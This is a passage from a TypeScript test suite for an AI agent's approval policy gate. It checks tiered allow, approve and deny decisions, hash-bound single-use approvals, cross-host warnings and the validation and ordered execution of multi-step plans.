      const pending = gate.listPending();
      expect(pending.length).toBe(5);
      expect(pending.map((p) => p.hostBadge)).toEqual([
        "local",
        "work-phi",
        "local",
        "work-b",
        "work-phi",
      ]);
    } finally {
      db.close();
    }
  });

  it("aligns JCS canonicalJson and actionHash with Unharness and migrates legacy approvals tables", () => {
    // RFC 8785 JCS semantics: omit undefined keys, null undefined array items, normalize -0, reject non-finite.
    expect(canonicalJson({ b: undefined, a: 1, z: -0 })).toBe('{"a":1,"z":0}');
    expect(canonicalJson([1, undefined, 2])).toBe("[1,null,2]");
    expect(() => canonicalJson(Number.NaN)).toThrow(TypeError);
    expect(() => canonicalJson(Number.POSITIVE_INFINITY)).toThrow(TypeError);
    expect(hashToolAction("mail_send", { b: 2, a: 1 })).toBe(
      `sha256:${hashToolInvocation("mail_send", { a: 1, b: 2 })}`,
    );

    // Legacy approvals table (without title/host_badge/warnings_json/preview_json) migrates cleanly.
    const db = new Database(":memory:");
    try {
      db.exec(`
        CREATE TABLE approvals (
          id TEXT PRIMARY KEY,
          tool_name TEXT NOT NULL,
          args_json TEXT NOT NULL,
          args_hash TEXT NOT NULL,
          summary TEXT NOT NULL,
          status TEXT NOT NULL,
          created_at INTEGER NOT NULL,
          expires_at INTEGER NOT NULL,
          resolved_at INTEGER
        );
      `);
      const legacyHash = hashToolInvocation("imessage_send", { to: "+15550100", text: "Hi" });
      db.prepare(
        `INSERT INTO approvals (id, tool_name, args_json, args_hash, summary, status, created_at, expires_at, resolved_at)
         VALUES ('appr_legacy', 'imessage_send', '{"text":"Hi","to":"+15550100"}', ?, 'Legacy summary', 'pending', 1000, 9999999999999, NULL)`,
      ).run(legacyHash);

      const gate = new PolicyGate(db, basePolicy);
      const legacy = gate.get("appr_legacy");
      expect(legacy?.title).toBe("Legacy summary");
      expect(legacy?.hostBadge).toBeNull();
      expect(legacy?.warnings).toEqual([]);
      expect(legacy?.previewJson).toBe("{}");
      expect(legacy?.actionHash).toBe(`sha256:${legacyHash}`);
    } finally {
      db.close();
    }
  });

  it("enforces expectedHash fail-closed without consuming the approval and keeps duplicate/expired resolutions atomic", () => {
    const db = new Database(":memory:");
    try {
      const now = 1_700_000_000_000;
      const gate = new PolicyGate(db, basePolicy, { ttlMs: 60_000 });
      const args = { to: "+15550100", text: "Confirm appointment" };
      const pending = gate.requestApproval("imessage_send", args, "Send iMessage", now);

      // Mismatched hash (wrong hex, wrong prefix, or tampered args) fails closed without consuming.
      const wrongHex = "0".repeat(64);
      expect(
        gate.resolveWithResult(pending.id, "approved", {
          expectedHash: `sha256:${wrongHex}`,
          now: now + 1000,
        }),
      ).toEqual({ ok: false, error: "action_hash_mismatch" });
      expect(
        gate.resolveWithResult(pending.id, "approved", {
          expectedHash: `md5:${pending.argsHash}`,
          now: now + 1000,
        }),
      ).toEqual({ ok: false, error: "action_hash_mismatch" });
      expect(
        gate.resolve(pending.id, "approved", {
          expectedHash: hashToolAction("imessage_send", { to: "+15550100", text: "Tampered" }),
          now: now + 1000,
        }),
      ).toBeNull();

      // Approval MUST still be pending after mismatched attempts.
      expect(gate.get(pending.id)?.status).toBe("pending");

      // Matching canonical actionHash (`sha256:<hex>`) resolves cleanly once.
      const resolved = gate.resolveWithResult(pending.id, "approved", {
        expectedHash: pending.actionHash,
        now: now + 2000,
      });
      expect(resolved.ok).toBe(true);
      if (resolved.ok) {
        expect(resolved.approval.status).toBe("approved");
        expect(resolved.approval.resolvedAt).toBe(now + 2000);
      }

      // Duplicate resolution fails atomically with `already_resolved`.
      expect(
        gate.resolveWithResult(pending.id, "denied", {
          expectedHash: pending.actionHash,
          now: now + 3000,
        }),
      ).toEqual({ ok: false, error: "already_resolved" });
      expect(gate.get(pending.id)?.status).toBe("approved");

      // Matching raw argsHash (`<64-hex>`) also succeeds.
      const second = gate.requestApproval(
        "imessage_send",
        { to: "+15550101", text: "Second" },
        "Send second",
        now,
      );
      const secondResolved = gate.resolveWithResult(second.id, "denied", {
        expectedHash: second.argsHash,
        now: now + 4000,
      });
      expect(secondResolved.ok).toBe(true);
      if (secondResolved.ok) {
        expect(secondResolved.approval.status).toBe("denied");
      }

      // Expired approval fails atomically with `expired` even with exact expectedHash.
      const expiring = gate.requestApproval(
        "imessage_send",
        { to: "+15550102", text: "Late" },
        "Send late",
        now,
      );
      expect(
        gate.resolveWithResult(expiring.id, "approved", {
          expectedHash: expiring.actionHash,
          now: now + 60_000,
        }),
      ).toEqual({ ok: false, error: "expired" });
      expect(gate.get(expiring.id)?.status).toBe("expired");

      // Unknown approval ID returns `not_found`.
      expect(
        gate.resolveWithResult("appr_missing", "approved", {
          expectedHash: pending.actionHash,
          now: now + 1000,
        }),
      ).toEqual({ ok: false, error: "not_found" });
    } finally {
      db.close();
    }
  });

  it("preserves Telegram approval summary and /approvals formatting backward compatibility", async () => {
    const db = new Database(":memory:");
    try {
      const now = 1_700_000_000_000;
      const gate = new PolicyGate(db, basePolicy, {
        ttlMs: 15 * 60_000,
        mcpServers: {
          work_b: {
            enabled: true,
            host: "work-b",
            delegation: "approve",
            lazy: true,
            command: ["echo"],
            allow_tools: ["slack_reply_item"],
          },
        },
      });

      const decision = gate.evaluate(
        "mcp_work_b_slack_reply_item",
        { item_key: "slack:C9:9.0", text: "Sounds good" },
        { sourceHost: "work-a" },
      );
      expect(decision.tier).toBe("approve");
      if (decision.tier !== "approve") return;

      const record = gate.requestApproval(
        "mcp_work_b_slack_reply_item",
        { item_key: "slack:C9:9.0", text: "Sounds good" },
        decision.summary,
        now,
        { evalContext: { sourceHost: "work-a" } },
      );

      // Summary keeps the exact legacy Telegram banner + [host: ...] formatting.
      expect(record.summary).toBe(
        'CROSS-HOST WARNING (source: work-a -> target: work-b)\n[host: work-b] slack_reply_item · item=slack:C9:9.0 · "Sounds good"',
      );
      // Telegram /approvals command renders identically using record.id, expiresAt, and summary.
      const rendered = formatApprovalsCommand([record], now + 3 * 60_000);
      expect(rendered).toContain(`- \`${record.id}\` · expires in 12m`);
      expect(rendered).toContain(record.summary);
      expect(rendered).toContain("Reply `/approve <id>` or `/deny <id>`.");
    } finally {
      db.close();
    }
  });

  it("evaluates personal allowlists for explicitly configured macos_bridge MCP write tools while keeping non-allowlisted and non-bridge targets Tier-2", () => {
    const db = new Database(":memory:");
    try {
      const gate = new PolicyGate(db, basePolicy, {
        integrations: {
          reminders: { allow_lists: ["Agent", "Watch"] },
          notes: scratchNotes,
          calendar: { allow_calendars: ["Personal", "Side"] },
        },
        mcpServers: {
          mac_host: {
            enabled: true,
            host: "mac-host",
            macos_bridge: true,
            lazy: true,
            command: ["echo"],
            allow_tools: [
              "calendar_events",
              "calendar_create",
              "calendar_update",
              "calendar_delete",
              "reminders_add",
              "reminders_complete",
              "notes_write",
              "imessage_send",
            ],
            approve_tools: [
              "calendar_create",
              "calendar_update",
              "calendar_delete",
              "reminders_add",
              "reminders_complete",
              "notes_write",
              "imessage_send",
            ],
          },
          ext_mcp: {
            enabled: true,
            host: "ext-host",
            macos_bridge: false,
            lazy: true,
            command: ["echo"],
            allow_tools: ["calendar_create", "reminders_add", "notes_write"],
          },
        },
      });

      // Bridged macOS calendar_create: allowlisted single & batch auto-allow; non-allowlisted, omitted, or mixed batch require Tier-2.
      expect(
        gate.evaluate("mcp_mac_host_calendar_create", {
          calendar: "personal",
          title: "Gym",
          start_iso: "2026-12-14T15:00:00Z",
          end_iso: "2026-12-14T16:00:00Z",
        }),
      ).toEqual({ tier: "allow" });
      expect(
        gate.evaluate("mcp_mac_host_calendar_create", {
          events: [
            {
              calendar: "Personal",
              title: "A",
              start_iso: "2026-12-14T15:00:00Z",
              end_iso: "2026-12-14T15:30:00Z",
            },
            {
              calendar: "side",
              title: "B",
              start_iso: "2026-12-14T16:00:00Z",
              end_iso: "2026-12-14T16:30:00Z",
            },
          ],
        }),
      ).toEqual({ tier: "allow" });
      const mixedBatch = gate.evaluate("mcp_mac_host_calendar_create", {
        calendar: "Personal",
        events: [
          {
            title: "A",
            start_iso: "2026-12-14T15:00:00Z",
            end_iso: "2026-12-14T15:30:00Z",
          },
          {
            calendar: "Shared Work",
            title: "B",
            start_iso: "2026-12-14T16:00:00Z",
            end_iso: "2026-12-14T16:30:00Z",
          },
        ],
      });
      expect(mixedBatch.tier).toBe("approve");
      if (mixedBatch.tier === "approve") {
        expect(mixedBatch.summary).toContain("[host: mac-host] calendar_create");
      }
      expect(gate.evaluate("mcp_mac_host_calendar_create", { title: "No cal" }).tier).toBe(
        "approve",
      );

      // Bridged macOS calendar_update: allowlisted source & target auto-allow; non-allowlisted target requires Tier-2.
      expect(
        gate.evaluate("mcp_mac_host_calendar_update", {
          id: "evt-1",
          calendar: "Personal",
          target_calendar: "Side",
        }),
      ).toEqual({ tier: "allow" });
      expect(
        gate.evaluate("mcp_mac_host_calendar_update", {
          id: "evt-1",
          calendar: "Personal",
          target_calendar: "Shared Work",
        }).tier,
      ).toBe("approve");

      // Bridged macOS calendar_delete & imessage_send ALWAYS require Tier-2 approval.
      expect(
        gate.evaluate("mcp_mac_host_calendar_delete", {
          id: "evt-1",
          calendar: "Personal",
        }).tier,
      ).toBe("approve");
      expect(
        gate.evaluate("mcp_mac_host_imessage_send", {
          to: "+15550100",
          text: "Hi",
        }).tier,
      ).toBe("approve");

      // Bridged macOS reminders_add / reminders_complete & notes_write respect allowlists case-insensitively.
      expect(
        gate.evaluate("mcp_mac_host_reminders_add", { list: "agent", title: "Buy milk" }),
      ).toEqual({ tier: "allow" });
      expect(
        gate.evaluate("mcp_mac_host_reminders_complete", { list: "Watch", id: "rem-1" }),
      ).toEqual({ tier: "allow" });
      expect(
        gate.evaluate("mcp_mac_host_reminders_add", { list: "Work", title: "Escalate" }).tier,
      ).toBe("approve");
      expect(
        gate.evaluate("mcp_mac_host_notes_write", {
          mode: "create",
          folder: "scratch",
          title: "Log",
          text: "Entry",
        }),
      ).toEqual({ tier: "allow" });
      expect(
        gate.evaluate("mcp_mac_host_notes_write", {
          mode: "replace",
          folder: "Scratch",
          id: "note-1",
          text: "Entry",
        }).tier,
      ).toBe("approve");
      expect(
        gate.evaluate("mcp_mac_host_notes_write", {
          mode: "create",
          folder: "Private",
          title: "Log",
          text: "Entry",
        }).tier,
      ).toBe("approve");

      // Non-bridge external MCP server with identical tool names NEVER receives personal allowlist auto-allow.
      expect(
        gate.evaluate("mcp_ext_mcp_calendar_create", { calendar: "Personal", title: "External" })
          .tier,
      ).toBe("approve");
      expect(
        gate.evaluate("mcp_ext_mcp_reminders_add", { list: "Agent", title: "External" }).tier,
      ).toBe("approve");
      expect(
        gate.evaluate("mcp_ext_mcp_notes_write", {
          mode: "create",
          folder: "Scratch",
          title: "External",
        }).tier,
      ).toBe("approve");
    } finally {
      db.close();
    }
  });

  it("never weakens cross-host warnings, restricted-host rules, delegation rungs, or policy.deny for bridged macOS allowlists", () => {
    const db = new Database(":memory:");
    try {
      const gate = new PolicyGate(
        db,
        {
          ...basePolicy,
          deny: ["mcp_mac_host_notes_write"],
        },
        {
          integrations: {
            reminders: { allow_lists: ["Agent"] },
            notes: scratchNotes,
            calendar: { allow_calendars: ["Personal"] },
          },
          hostTrustProfiles: new Map([
            ["mac-host", "standard"],
            ["mac-restricted", "restricted"],
          ]),
          mcpServers: {
            mac_host: {
              enabled: true,
              host: "mac-host",
              macos_bridge: true,
              lazy: true,
              command: ["echo"],
              allow_tools: ["calendar_create", "reminders_add", "notes_write"],
            },
            mac_restricted: {
              enabled: true,
              host: "mac-restricted",
              macos_bridge: true,
              lazy: true,
              command: ["echo"],
              allow_tools: ["calendar_create", "reminders_add"],
              approve_tools: ["calendar_create"],
            },
            mac_observe: {
              enabled: true,
              host: "mac-observe",
              macos_bridge: true,
              delegation: "observe",
              lazy: true,
              command: ["echo"],
              allow_tools: ["calendar_create"],
            },
          },
        },
      );

      // Same-host turn allows allowlisted calendar write, while cross-host turn forces Tier-2 with CROSS-HOST WARNING.
      expect(
        gate.evaluate(
          "mcp_mac_host_calendar_create",
          { calendar: "Personal", title: "Dentist" },
          { sourceHost: "mac-host" },
        ),
      ).toEqual({ tier: "allow" });
      const crossHost = gate.evaluate(
        "mcp_mac_host_calendar_create",
        { calendar: "Personal", title: "Dentist" },
        { sourceHost: "work-a" },
      );
      expect(crossHost.tier).toBe("approve");
      if (crossHost.tier === "approve") {
        expect(crossHost.summary).toContain(
          "CROSS-HOST WARNING (source: work-a -> target: mac-host)",
        );
      }

      // Restricted host never auto-allows via personal allowlists: approve_tools stays Tier-2, unlisted writes stay Tier-3 deny.
      const restrictedApprove = gate.evaluate("mcp_mac_restricted_calendar_create", {
        calendar: "Personal",
        title: "Dentist",
      });
      expect(restrictedApprove.tier).toBe("approve");
      if (restrictedApprove.tier === "approve") {
        expect(restrictedApprove.summary).toContain("[host: mac-restricted | restricted]");
      }
      expect(
        gate.evaluate("mcp_mac_restricted_reminders_add", { list: "Agent", title: "Task" }).tier,
      ).toBe("deny");

      // Delegation rung "observe" stays hard-denied even with macos_bridge: true and allowlisted target.
      expect(
        gate.evaluate("mcp_mac_observe_calendar_create", {
          calendar: "Personal",
          title: "Blocked",
        }).tier,
      ).toBe("deny");

      // policy.deny stays hard-denied even with macos_bridge: true and allowlisted folder.
      expect(
        gate.evaluate("mcp_mac_host_notes_write", {
          mode: "create",
          folder: "Scratch",
          title: "Blocked",
        }).tier,
      ).toBe("deny");
    } finally {
      db.close();
    }
  });

  it("auto-allows read-only bridged host tools, gates mutating tools fail-closed, and honors auto_allow_tools for herdr_watch", () => {
    const db = new Database(":memory:");
    try {
      const gate = new PolicyGate(db, basePolicy, {
        mcpServers: {
          mac_host: {
            enabled: true,
            host: "mac-host",
            macos_bridge: true,
            lazy: true,
            command: ["echo"],
            allow_tools: [
              "herdr_snapshot",
              "host_time",
              "watch_sources",
              "watch_inbox",
              "watch_followups",
              "herdr_read",
              "herdr_open",
              "herdr_agent_start",
              "herdr_agent_prompt",
              "herdr_pane_close",
              "herdr_watch",
              "tell_notify",
              "tell_cancel_alert",
            ],
            auto_allow_tools: ["herdr_watch"],
          },
          mac_strict: {
            enabled: true,
            host: "mac-strict",
            macos_bridge: true,
            lazy: true,
            command: ["echo"],
            allow_tools: ["herdr_snapshot", "herdr_watch"],
            approve_tools: ["herdr_snapshot"],
          },
        },
      });

      // Read-only bridged host tools stay Tier-1 auto-allow without spurious approval prompts.
      for (const tool of [
        "mcp_mac_host_herdr_snapshot",
        "mcp_mac_host_host_time",
        "mcp_mac_host_watch_sources",
        "mcp_mac_host_watch_inbox",
        "mcp_mac_host_watch_followups",
        "mcp_mac_host_herdr_read",
      ]) {
        expect(gate.evaluate(tool, {})).toEqual({ tier: "allow" });
      }

      // Mutating / non-read bridged host tools fail closed to Tier-2 approval even when omitted from approve_tools.
      // Bridged herdr_open and herdr_agent_start deny missing workspace_label/tab_label before approval.
      for (const tool of ["mcp_mac_host_herdr_open", "mcp_mac_host_herdr_agent_start"]) {
        expect(gate.evaluate(tool, {}).tier).toBe("deny");
        expect(gate.evaluate(tool, { workspace_label: "sp-host", tab_label: "tb-host" }).tier).toBe(
          "approve",
        );
      }
      for (const tool of [
        "mcp_mac_host_herdr_agent_prompt",
        "mcp_mac_host_herdr_pane_close",
        "mcp_mac_host_tell_notify",
        "mcp_mac_host_tell_cancel_alert",
      ]) {
        expect(gate.evaluate(tool, {}).tier).toBe("approve");
      }

      // Low-risk non-read tool herdr_watch auto-allows when explicitly listed in auto_allow_tools
      // on same-host / local turns, fails closed without auto_allow_tools, and still triggers
      // CROSS-HOST WARNING when invoked from another host's turn.
      expect(gate.evaluate("mcp_mac_host_herdr_watch", { action: "list" })).toEqual({
        tier: "allow",
      });
      expect(
        gate.evaluate("mcp_mac_host_herdr_watch", { action: "list" }, { sourceHost: "mac-host" }),
      ).toEqual({ tier: "allow" });
      const crossHostWatch = gate.evaluate(
        "mcp_mac_host_herdr_watch",
        { action: "watch", name: "worker-1" },
        { sourceHost: "work-a" },
      );
      expect(crossHostWatch.tier).toBe("approve");
      if (crossHostWatch.tier === "approve") {
        expect(crossHostWatch.summary).toContain(
          "CROSS-HOST WARNING (source: work-a -> target: mac-host)",
        );
      }
      expect(gate.evaluate("mcp_mac_strict_herdr_watch", { action: "list" }).tier).toBe("approve");

      // Explicit approve_tools can still force a read-only bridged tool into Tier-2 approval.
      expect(gate.evaluate("mcp_mac_strict_herdr_snapshot", {}).tier).toBe("approve");
    } finally {
      db.close();
    }
  });

  it("gates bridged system_action at Tier-2 with the host badge and keeps bridged system_info read-only", () => {
    const db = new Database(":memory:");
    try {
      const desk = {
        enabled: true,
        host: "desk-host",
        macos_bridge: true,
        lazy: true,
        command: ["echo"],
        allow_tools: ["system_info", "system_action"],
      };
      const gate = new PolicyGate(db, basePolicy, {
        mcpServers: {
          desk,
          desk_auto: { ...desk, auto_allow_tools: ["system_action"] },
        },
      });

      expect(gate.evaluate("mcp_desk_system_info", { action: "power_assertions" })).toEqual({
        tier: "allow",
      });
      const keepAwake = gate.evaluate("mcp_desk_system_action", {
        action: "keep_awake",
        duration_minutes: 10,
      });
      expect(keepAwake.tier).toBe("approve");
      if (keepAwake.tier === "approve") {
        expect(keepAwake.summary).toContain("[host: desk-host] system_action");
      }
      expect(gate.evaluate("mcp_desk_auto_system_action", { action: "keep_awake" })).toEqual({
        tier: "allow",
      });
    } finally {
      db.close();
    }
  });

  it("enforces Tier-2 approval for Linkding write/batch tools while keeping read-only Linkding tools Tier-1", () => {
    const db = new Database(":memory:");
    try {
      // Even with policy.approve empty, Linkding write tools fail closed to Tier-2 approval.
      const gate = new PolicyGate(db, {
        deny: [],
        approve: [],
      });

      for (const readTool of ["linkding_bookmarks", "linkding_tags", "linkding_bookmark_get"]) {
        expect(gate.evaluate(readTool, { id: 1 })).toEqual({ tier: "allow" });
      }

      const writeCases: Array<{ tool: string; args: Record<string, unknown>; snippet: string }> = [
        {
          tool: "linkding_bookmark_create",
          args: { url: "https://example.com/article", title: "Article", tag_names: ["tech"] },
          snippet: "Create Linkding bookmark",
        },
        {
          tool: "linkding_bookmark_update",
          args: { id: 42, title: "Updated", unread: false },
          snippet: "Update Linkding bookmark #42",
        },
        {
          tool: "linkding_bookmark_archive",
          args: { id: 42, archived: true },
          snippet: "Archive Linkding bookmark #42",
        },
        {
          tool: "linkding_bookmarks_batch_update",
          args: { items: [{ id: 10, add_tags: ["reading"], archive: true }] },
          snippet: "Batch update 1 Linkding bookmark(s)",
        },
      ];

      for (const { tool, args, snippet } of writeCases) {
        const decision = gate.evaluate(tool, args);
        expect(decision.tier).toBe("approve");
        if (decision.tier === "approve") {
          expect(decision.summary).toContain(snippet);
          const record = gate.requestApproval(tool, args, decision.summary);
          expect(record.hostBadge).toBe("linkding");
        }
      }

      // Single-use approval binds to canonical arguments and rejects tampered args.
      const batchArgs = { items: [{ id: 10, add_tags: ["reading"], archive: true }] };
      const pending = gate.requestApproval(
        "linkding_bookmarks_batch_update",
        batchArgs,
        "Batch update 1 Linkding bookmark(s)",
      );
      gate.resolve(pending.id, "approved");
      expect(
        gate.consumeApproved("linkding_bookmarks_batch_update", {
          items: [{ id: 10, add_tags: ["reading"], archive: false }],
        }),
      ).toBeNull();
      expect(gate.consumeApproved("linkding_bookmarks_batch_update", batchArgs)?.id).toBe(
        pending.id,
      );
      expect(gate.consumeApproved("linkding_bookmarks_batch_update", batchArgs)).toBeNull();
    } finally {
      db.close();
    }
  });

  it("validates propose_plan steps up front and rejects denied, malformed, unknown, or nested plans before prompting", async () => {
    const db = new Database(":memory:");
    try {
      const notified: ApprovalRecord[] = [];
      const remindersAdd = defineTool({
        name: "reminders_add",
        description: "Add reminder",
        parameters: Type.Object(
          { title: Type.String({ minLength: 1 }), list: Type.Optional(Type.String()) },
          { additionalProperties: false },
        ),
        async execute(args) {
          return { content: [{ type: "text", text: `added:${args.title}` }] };
        },
      });
      const dangerousTool = defineTool({
        name: "dangerous_tool",
        description: "Denied tool",
        parameters: Type.Object({}, { additionalProperties: false }),
        async execute() {
          return { content: [{ type: "text", text: "nope" }] };
        },
      });
      const haCallService = defineTool({
        name: "ha_call_service",
        description: "Home Assistant service call",
        parameters: Type.Object(
          {
            domain: Type.String(),
            service: Type.String(),
            entity_id: Type.String(),
          },
          { additionalProperties: false },
        ),
        async execute() {
          return { content: [{ type: "text", text: "ok" }] };
        },
      });
      const runtimeOnlyTool = defineTool({
        name: "ask_user",
        description: "Interactive runtime-only tool",
        parameters: Type.Object({ prompt: Type.String() }),
        async execute(args, _api) {
          return { content: [{ type: "text", text: args.prompt }] };
        },
      });

      const gate = new PolicyGate(
        db,
        { ...basePolicy, approve: [] }, // even with empty policy.approve, propose_plan stays Tier-2
        {
          onApprovalRequested: (a) => {
            notified.push(a);
          },
          homeAssistant: {
            enabled: true,
            base_url: "http://ha.local:8123",
            allow_insecure_local: true,
            token_env: "HOME_ASSISTANT_TOKEN",
            timeout_ms: 5000,
            max_output_chars: 16_000,
            allowed_domains: ["light"],
            allow_services: ["light.turn_on"],
            allow_entities: ["light.office"],
          },
          hostTrustProfiles: new Map([["work-a", "restricted"]]),
          mcpServers: {
            work: {
              enabled: true,
              host: "work-a",
              delegation: "approve",
              command: ["echo"],
              allow_tools: ["slack_post"],
              approve_tools: ["slack_post"],
            },
          },
        },
      );
      const mcpWorkPost = defineTool({
        name: "mcp_work_slack_post",
        description: "Post to work slack",
        parameters: Type.Object({ text: Type.String() }),
        async execute(args) {
          return { content: [{ type: "text", text: args.text }] };
        },
      });
      const planTool = createProposePlanTool(gate);
      gate.setTools([
        remindersAdd,
        dangerousTool,
        haCallService,
        runtimeOnlyTool,
        mcpWorkPost,
        planTool,
      ]);

      const invalidPlans: Array<{ label: string; args: Record<string, unknown>; match: RegExp }> = [
        { label: "empty steps", args: { steps: [] }, match: /non-empty array/i },
        {
          label: "extra top-level field",
          args: { steps: [{ tool_name: "reminders_add", args: { title: "a" } }], extra: true },
          match: /unexpected field "extra"/i,
        },
        {
          label: "malformed step",
          args: { steps: ["not-an-object"] },
          match: /Step 1: malformed step/i,
        },
        {
          label: "extra step field",
          args: {
            steps: [{ tool_name: "reminders_add", args: { title: "a" }, summary: "spoofed" }],
          },
          match: /Step 1: unexpected field "summary"/i,
        },
        {
          label: "malformed args",
          args: { steps: [{ tool_name: "reminders_add", args: "bad" }] },
          match: /Step 1 \(reminders_add\): malformed args/i,
        },
        {
          label: "unknown tool",
          args: { steps: [{ tool_name: "nonexistent_tool", args: {} }] },
          match: /Step 1: unknown tool "nonexistent_tool"/i,
        },
        {
          label: "nested propose_plan",
          args: {
            steps: [
              {
                tool_name: PROPOSE_PLAN_TOOL_NAME,
                args: { steps: [{ tool_name: "reminders_add", args: { title: "x" } }] },
              },
            ],
          },
          match: /nested propose_plan/i,
        },
        {
          label: "schema violation on step args",
          args: { steps: [{ tool_name: "reminders_add", args: { title: "" } }] },
          match: /Step 1 \(reminders_add\): invalid arguments/i,
        },
        {
          label: "denied by policy.deny",
          args: {
            steps: [
              { tool_name: "reminders_add", args: { title: "valid first" } },
              { tool_name: "dangerous_tool", args: {} },
            ],
          },
          match: /Step 2 \(dangerous_tool\) denied by policy/i,
        },
        {
          label: "denied by integration validateMutation",
          args: {
            steps: [
              {
                tool_name: "ha_call_service",
                args: { domain: "lock", service: "unlock", entity_id: "lock.front_door" },
              },
            ],
          },
          match: /Step 1 \(ha_call_service\) denied by policy/i,
        },
        {
          label: "runtime-only interactive tool",
          args: { steps: [{ tool_name: "ask_user", args: { prompt: "hi?" } }] },
          match: /requires interactive conversation runtime/i,
        },
      ];

      for (const tc of invalidPlans) {
        const res = await gate.checkToolCall({
          type: "toolCall",
          id: `call_${tc.label}`,
          name: PROPOSE_PLAN_TOOL_NAME,
          arguments: tc.args as never,
        });
        expect(res?.block).toMatch(tc.match);
      }

      // None of the rejected plans may prompt the operator or persist a pending approval.
      expect(notified).toHaveLength(0);
      expect(gate.listPending()).toHaveLength(0);

      // A valid plan with a restricted/cross-host step prompts once and propagates warnings.
      const validPlanArgs = {
        steps: [
          { tool_name: "reminders_add", args: { list: "Work", title: "Follow up" } },
          { tool_name: "mcp_work_slack_post", args: { text: "Status update" } },
        ],
      };
      const block = await gate.checkToolCall(
        {
          type: "toolCall",
          id: "call_valid_plan",
          name: PROPOSE_PLAN_TOOL_NAME,
          arguments: validPlanArgs as never,
        },
        { sourceHosts: ["home-mac"] },
      );
      expect(block?.block).toContain("Approval required");
      expect(notified).toHaveLength(1);
      const pending = notified[0];
      expect(pending).toBeDefined();
      if (!pending) throw new Error("expected pending approval");
      expect(pending.toolName).toBe(PROPOSE_PLAN_TOOL_NAME);
      expect(pending.actionHash).toBe(hashToolAction(PROPOSE_PLAN_TOOL_NAME, validPlanArgs));
      expect(pending.warnings).toContain("RESTRICTED");
      expect(pending.warnings.some((w) => w.startsWith("CROSS-HOST WARNING"))).toBe(true);
      expect(pending.summary).toContain("Plan (2 steps):");
    } finally {
      db.close();
    }
  });

  it("consumes propose_plan approval once, executes steps in order with revalidation, and halts at first failure", async () => {
    const db = new Database(":memory:");
    try {
      const executionLog: string[] = [];
      let failSecond = false;

      const stepOneTool = defineTool({
        name: "reminders_add",
        description: "Add reminder",
        parameters: Type.Object(
          { title: Type.String({ minLength: 1 }), list: Type.Optional(Type.String()) },
          { additionalProperties: false },
        ),
        async execute(args) {
          executionLog.push(`reminders_add:${args.title}`);
          return { content: [{ type: "text", text: `created:${args.title}` }] };
        },
      });
      const stepTwoTool = defineTool({
        name: "imessage_send",
        description: "Send iMessage",
        parameters: Type.Object(
          { to: Type.String({ minLength: 1 }), text: Type.String({ minLength: 1 }) },
          { additionalProperties: false },
        ),
        async execute(args) {
          executionLog.push(`imessage_send:${args.to}:${args.text}`);
          if (failSecond) {
            throw new Error("Messages.app unavailable");
          }
          return { content: [{ type: "text", text: `sent:${args.to}` }] };
        },
      });
      const stepThreeTool = defineTool({
        name: "notes_write",
        description: "Write note",
        parameters: Type.Object(
          {
            mode: Type.String(),
            folder: Type.String(),
            id: Type.String(),
            text: Type.String({ minLength: 1 }),
          },
          { additionalProperties: false },
        ),
        async execute(args) {
          executionLog.push(`notes_write:${args.id}`);
          return { content: [{ type: "text", text: `replaced:${args.id}` }] };
        },
      });

      const gate = new PolicyGate(db, basePolicy, { integrations: baseIntegrations });
      const planTool = createProposePlanTool(gate);
      gate.setTools([stepOneTool, stepTwoTool, stepThreeTool, planTool]);

      const planArgs = {
        steps: [
          { tool_name: "reminders_add", args: { list: "Work", title: "Step 1" } },
          { tool_name: "imessage_send", args: { to: "+15550100", text: "Step 2" } },
          {
            tool_name: "notes_write",
            args: { mode: "replace", folder: "Scratch", id: "note-1", text: "Step 3" },
          },
        ],
      };

      // 1. First call requests one approval over the ordered steps.
      const firstBlock = await gate.checkToolCall({
        type: "toolCall",
        id: "plan_1",
        name: PROPOSE_PLAN_TOOL_NAME,
        arguments: planArgs as never,
      });
      expect(firstBlock?.block).toContain("Approval required");
      const [pending] = gate.listPending();
      expect(pending).toBeDefined();
      if (!pending) throw new Error("expected pending plan approval");

      // Reordered steps produce a different hash and fail expectedHash without consuming.
      const reorderedHash = hashToolAction(PROPOSE_PLAN_TOOL_NAME, {
        steps: [planArgs.steps[1], planArgs.steps[0], planArgs.steps[2]],
      });
      expect(
        gate.resolveWithResult(pending.id, "approved", { expectedHash: reorderedHash }),
      ).toEqual({ ok: false, error: "action_hash_mismatch" });

      // Matching hash resolves cleanly.
      const resolved = gate.resolveWithResult(pending.id, "approved", {
        expectedHash: hashToolAction(PROPOSE_PLAN_TOOL_NAME, planArgs),
      });
      expect(resolved.ok).toBe(true);

      // Approving the plan does NOT grant standalone approval to an inner Tier-2 tool.
      expect(gate.consumeApproved("imessage_send", { to: "+15550100", text: "Step 2" })).toBeNull();

      // Consumes hash once; second checkToolCall with identical args blocks again.
      const allowed = await gate.checkToolCall({
        type: "toolCall",
        id: "plan_1_run",
        name: PROPOSE_PLAN_TOOL_NAME,
        arguments: planArgs as never,
      });
      expect(allowed).toBeUndefined();
      expect(gate.get(pending.id)?.status).toBe("consumed");

      const replayBlocked = await gate.checkToolCall({
        type: "toolCall",
        id: "plan_1_replay",
        name: PROPOSE_PLAN_TOOL_NAME,
        arguments: planArgs as never,
      });
      expect(replayBlocked?.block).toContain("Approval required");

      // Execute happy path: all 3 steps run in exact order.
      const okResult = await planTool.execute(
        planArgs as never,
        undefined as never,
        undefined as never,
      );
      expect((okResult as { isError?: boolean }).isError).toBeUndefined();
      const okReport = JSON.parse(
        (okResult as { content: Array<{ text: string }> }).content[0]?.text ?? "{}",
      ) as PlanExecutionReport;
      expect(okReport).toEqual({
        status: "completed",
        total_steps: 3,
        completed: [
          { step: 1, tool_name: "reminders_add", output: "created:Step 1" },
          { step: 2, tool_name: "imessage_send", output: "sent:+15550100" },
          { step: 3, tool_name: "notes_write", output: "replaced:note-1" },
        ],
        failed: null,
        unrun: [],
      });
      expect(executionLog).toEqual([
        "reminders_add:Step 1",
        "imessage_send:+15550100:Step 2",
        "notes_write:note-1",
      ]);

      // 2. Halt at first failure: step 2 throws, step 3 does not run.
      executionLog.length = 0;
      failSecond = true;
      const failResult = await planTool.execute(
        planArgs as never,
        undefined as never,
        undefined as never,
      );
      expect((failResult as { isError?: boolean }).isError).toBe(true);
      const failReport = JSON.parse(
        (failResult as { content: Array<{ text: string }> }).content[0]?.text ?? "{}",
      ) as PlanExecutionReport;
      expect(failReport).toEqual({
        status: "failed",
        total_steps: 3,
        completed: [{ step: 1, tool_name: "reminders_add", output: "created:Step 1" }],
        failed: { step: 2, tool_name: "imessage_send", error: "Messages.app unavailable" },
        unrun: [{ step: 3, tool_name: "notes_write" }],
      });
